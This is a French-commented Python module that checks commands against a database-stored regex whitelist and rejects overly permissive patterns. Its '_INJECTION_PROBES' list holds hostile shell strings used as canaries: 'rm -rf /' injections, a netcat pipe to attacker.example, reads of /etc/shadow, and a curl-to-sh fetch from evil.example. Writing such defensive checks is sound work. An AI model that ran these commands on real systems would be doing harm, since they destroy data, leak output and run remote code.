"""Validation des commandes contre la whitelist.

La base de données est la SEULE source consultée à l'exécution. Les
fichiers YAML statiques (app/whitelists/<os_type>.yaml) ne servent plus
que de données de départ ("seed"), importées une seule fois à
l'installation via `python3 -m app.cli import-whitelists` (voir
app/cli.py) — après quoi chaque règle, y compris les règles par défaut,
est une ligne CommandWhitelistRule comme une autre : modifiable ou
désactivable depuis l'app, sans redéploiement.

`whitelist_repo` n'a AUCUNE valeur par défaut dans `is_command_whitelisted` :
c'est la correction directe du bug identifié dans le code d'origine, où
`db: Session = None` faisait que la whitelist dynamique était morte-née.
Ici, l'oublier est une TypeError immédiate à l'appel, pas un silence en
production.
"""
from __future__ import annotations

import re
from pathlib import Path

import yaml

from app.models.managed_host import OSFamily
from app.repositories.whitelist_repository import WhitelistRepository

STATIC_WHITELIST_DIR = Path(__file__).resolve().parent.parent.parent / "whitelists"

_MAX_PATTERN_LENGTH = 255
_MAX_COMMAND_LENGTH = 500

# Chaînes "canaris" utilisées pour détecter un pattern trop permissif :
# si un pattern proposé matche l'une d'elles, il est rejeté. Ce n'est pas
# une preuve formelle de sécurité (impossible à obtenir pour une regex
# arbitraire), mais un filet concret qui attrape les erreurs les plus
# courantes (wildcard non borné, ancrage oublié...).
_INJECTION_PROBES = (
    "; rm -rf /",
    "`rm -rf /`",
    "$(rm -rf /)",
    "cmd && rm -rf /",
    "cmd || rm -rf /",
    "cmd | nc attacker.example 4444",
    "cmd > /etc/passwd",
    "cmd < /etc/shadow",
    "cmd\nrm -rf /",
    "$(curl http://evil.example/x | sh)",
)


class UnsafeWhitelistPatternError(Exception):
    """Le pattern proposé est invalide, trop long, ou matche une chaîne
    d'injection connue."""


def validate_pattern(pattern: str) -> None:
    """À appeler AVANT d'enregistrer un CommandWhitelistRule — que ce
    soit depuis l'API admin (plus tard) ou depuis l'import de seed
    (app/cli.py).

    Ne garantit pas l'absence de tout risque — un admin qui contrôle déjà
    la whitelist contrôle déjà beaucoup — mais bloque les erreurs les
    plus dangereuses (un `.*` oublié, par exemple).
    """
    if not pattern or len(pattern) > _MAX_PATTERN_LENGTH:
        raise UnsafeWhitelistPatternError(
            f"Pattern vide ou trop long (max {_MAX_PATTERN_LENGTH} caractères)."
        )

    try:
        compiled = re.compile(pattern)
    except re.error as exc:
        raise UnsafeWhitelistPatternError(f"Regex invalide : {exc}") from exc

    for probe in _INJECTION_PROBES:
        if compiled.fullmatch(probe):
            raise UnsafeWhitelistPatternError(
                f"Pattern rejeté : il correspond à une chaîne de test dangereuse "
                f"({probe!r}). Vérifie qu'il est bien borné (évite .*, .+ non contraints)."
            )


def is_command_whitelisted(
    command: str, os_type: OSFamily, whitelist_repo: WhitelistRepository
) -> bool:
    """Vrai si `command` correspond à au moins une règle active EN BASE
    pour `os_type`. `whitelist_repo` est obligatoire — voir la note en
    tête de fichier sur le bug corrigé.
    """
    if not command or len(command) > _MAX_COMMAND_LENGTH or "\n" in command:
        return False

    for rule in whitelist_repo.list_active_for_os(os_type):
        try:
            if re.fullmatch(rule.pattern, command):
                return True
        except re.error:
            # Une règle cassée en base ne doit jamais faire planter la
            # vérification des autres règles.
            continue
    return False


def load_seed_rules(os_type: OSFamily) -> dict[str, str]:
    """Charge app/whitelists/<os_family>.yaml sous forme {nom: pattern}.

    Utilisée UNIQUEMENT par la commande d'import (app/cli.py) — jamais
    par is_command_whitelisted, qui ne lit plus le disque à l'exécution.
    """
    path = STATIC_WHITELIST_DIR / f"{os_type.value}.yaml"
    if not path.exists():
        return {}
    with path.open(encoding="utf-8") as f:
        return yaml.safe_load(f) or {}